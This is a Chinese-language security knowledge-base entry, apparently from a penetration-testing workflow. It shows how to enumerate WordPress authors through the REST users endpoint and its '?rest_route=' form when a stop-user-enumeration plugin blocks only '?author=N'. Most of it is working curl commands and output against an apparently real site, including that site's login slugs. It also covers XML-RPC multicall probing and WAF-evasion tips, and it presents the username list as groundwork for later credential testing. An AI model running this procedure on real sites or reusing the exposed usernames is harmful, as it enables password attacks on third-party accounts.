# WordPress：反枚举插件只护 `?author=`，REST 用户集合端点照常匿名吐作者

## 一句话结论
站点装了 stop-user-enumeration 类插件后，`GET /?author=1` 已被 403 拦下，容易被误判为“作者枚举已封堵”。但该插件只挂 author 查询参数这一条路径：同一站点的
`GET /wp-json/wp/v2/users?per_page=100` 与 `GET /?rest_route=/wp/v2/users&per_page=100`
仍返回 200 + 全站作者数组（id / name / slug / 作者归档 URL / Gravatar）。**插件在位 ≠ 覆盖到位。**

## 去重提示（同族既有条目，先复用再考虑新建）
- kb#14091：WordPress REST 用户枚举 + xmlrpc multicall 全开的通用 POC（含校准/批量流程）。
- kb#14076：端点级鉴权四态判据（users 200 / users-me 401 / 负控 404）+ vary 头穿透实验。
- kb#4632：`/wp-json/` 被前缀拦截时改 `?rest_route=` 的绕行打法。
- **本条只补一个判据**：反枚举插件（stop-user-enumeration）的覆盖缺口 —— `?author=N` 403 与 REST 200 同时成立。不要重复写通用枚举教程。

## 前置
- 目标为 WordPress 子域/站点（`/wp-json/` 返回路由表即可判定），REST API 未被整体禁用。
- 零账号、零 Cookie、零 Authorization。
- 本机有系统代理/mitm 时必须 `curl --noproxy '*'`，否则代理页/改写会造出假 200 或假 403。
- 全程只读 GET；`xmlrpc.php` 仅发 `system.listMethods` 这一个无害方法。

## 步骤

### S1 主判据：匿名枚举全部作者
```bash
H='<blog-host>'
UA='Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/131.0.0.0 Safari/537.36'
curl -sS --noproxy '*' -A "$UA" -D - "https://$H/wp-json/wp/v2/users?per_page=100"
```
判据：`HTTP 200` + `content-type: application/json` + 顶层是数组。
本例：`12177B`，13 个账号，字段 `id/name/url/description/link/slug/avatar_urls/meta/_links`（**无 email、无 roles**）。
`slug` 即 wp-login / XML-RPC 的登录名。材料中可见的 12 个 slug：`jaye, mexc-mena, kaylee, biginjapan, shaunt, mexc-indonesia, mexc-japan, mexc-latam, mexc-vietnam, mexc-wiki, mexc-ru, soer`（共 13 条，第 13 条被 per_page 之外截断）。
注意：`per_page=100` 也只回“可公开作者”，不保证等于后台全部账号。

### S2 等价形态（路径被 WAF 拦时用）
```bash
curl -sS --noproxy '*' -A "$UA" -o r2.json -w '%{http_code} %{size_download}\n' \
  "https://$H/?rest_route=/wp/v2/users&per_page=100"
```
本例 `200 / 12177B`，与 S1 **逐字节相同**。
⇒ 说明路径级拦截没有生效，两种形态都没被反枚举插件覆盖；也说明只封 `/wp-json/` 前缀的做法可被 query 形态绕过。

### S3 关键差分：证明反枚举插件在位但覆盖不全
```bash
curl -sS --noproxy '*' -A "$UA" -D - "https://$H/?author=1"
```
本例：`HTTP 403`，正文
```html
<div class="wp-die-message">forbidden - number in author name not allowed = 1</div>
```
这就是 **stop-user-enumeration** 插件的典型报错文案（`forbidden - number in author name not allowed = N`）。
三态合起来才有本条价值：
| 观测 | 含义 |
|---|---|
| `?author=1` → 403 + `number in author name not allowed` | 反枚举插件已安装且生效 |
| `/wp-json/wp/v2/users` → 200 + 数组 | REST 路径未被该插件覆盖 → 覆盖缺口成立 |
| `/?rest_route=/wp/v2/users` → 200 同内容 | 连 query 形态也没护到，不是路径级误判 |

### S4 XML-RPC 入口（只做 listMethods，别投 multicall 口令）
```bash
curl -sS --noproxy '*' -A "$UA" -H 'Content-Type: text/xml' \
  --data '<?xml version="1.0"?><methodCall><methodName>system.listMethods</methodName><params></params></methodCall>' \
  -D - "https://$H/xmlrpc.php"
```
本例：`HTTP 200`、`text/xml`、`4176B`，方法表含 `<string>system.multicall</string>`、`demo.sayHello`、`pingback.extensions.getPingbacks`、`mt.publishPost` 等。
**但不要把“listMethods 里有 multicall”当成“能批量”**：本例后续投 `system.multicall(demo.sayHello)` 到 `/xmlrpc.php` 与 `/xmlrpc.php/` 均返回 `HTTP 403 Access Denied`（Akamai edgesuite，带 `Reference 18.763219b8.*`），疑为 WAF 对 multicall 载荷签名拦截。
⇒ 分层结论：入口开放且自报 multicall 可用；**批量放大面未取得实测阳性**。要沿用 kb#177 的批量脚本，必须先在本目标上用错口令校准 403 形态，确认不是 WAF 页。

### S5 匿名写面负锚（顺手确认只是信息泄露、不是提权）
本例全部阴性，可作为同类站点的对照基线：
```bash
curl -sS --noproxy '*' -A "$UA" -X POST -H 'Content-Type: application/json' --data '{}' "https://$H/wp-json/wp/v2/posts"
# 401 {"code":"rest_cannot_create"}
curl -sS --noproxy '*' -A "$UA" -X POST -H 'Content-Type: application/json' --data '{}' "https://$H/wp-json/wp/v2/comments"
# 403 rest_comment_disabled
```

## 判据汇总
| 观测 | 结论 |
|---|---|
| `/wp-json/wp/v2/users?per_page=100` → 200 + 非空数组 | 匿名用户枚举成立 |
| `/?author=1` → 403 且含 `number in author name not allowed` | 反枚举插件在位，但只拦 author 数字参数 |
| `/?rest_route=/wp/v2/users` → 200 且与上者同字节 | 覆盖缺口真实存在，非路径大小写/编码误判 |
| `xmlrpc.php` listMethods 200 且含 system.multicall | 入口开放；**不等于**能放大（见 403 负锚） |
| multicall 请求体 → 403 Access Denied / WAF 页 | 放大面未证，报告里必须写成“未实测”，不能写成“可批量” |
| `?author=1` 不被拦且 REST 也 200 | 插件可能根本没装/没启用，结论退化为 WP 默认行为，本条判据不成立 |

## 常见失败原因
| 现象 | 原因 / 处置 |
|---|---|
| `?author=1` 返回 301 → `/author/<slug>/` | 反枚举插件没生效或无此插件；退回 WP 默认行为，改用 301 交叉确认枚举 |
| `/wp-json/wp/v2/users` 401 `rest_cannot_access` / 404 `rest_no_route` | 安全插件禁用了 users 集合，或固定链接未开启；换 `?rest_route=`，再不行走 `?author=N` 与 sitemap |
| 200 但 `[]` | 站点过滤了匿名用户集合；换 `?author=N` 逐个试 |
| 200 但 body 是首页 HTML | CDN/WAF 把 REST 路径重写成首页；换 `/?rest_route=` 或 `/index.php?rest_route=` |
| 403 固定字节 HTML（非插件文案） | 边缘 WAF（本例 Akamai）拦截，降速/换出口/回源直连，注意别把 WAF 页当成插件生效 |
| `xmlrpc.php` 405/404 | XML-RPC 被服务端或插件禁用，退回单个接口面 |
| `readme.html` 403 | 边缘直接拒绝，是常见姿态，不作为版本判据；版本从 `/wp-json/` 的 `generator` 或静态资源 `ver=` 取 |

## 定级与边界
- 单独看只泄露作者 id/name/slug（无 email、无 roles、无口令），**low**。
- 真实价值是两条：① 反枚举插件的覆盖缺口是**可复用的判据**（很多站以为装了插件就安全）；② 为后续凭据强度验证提供准确用户名清单 + XML-RPC 入口。
- 本轮**未做任何口令尝试**；multicall 放大被边缘 403 挡住，未取得阳性。报告里必须把“枚举成立”“XML-RPC 入口开放”“批量放大未实测”三件事分开写。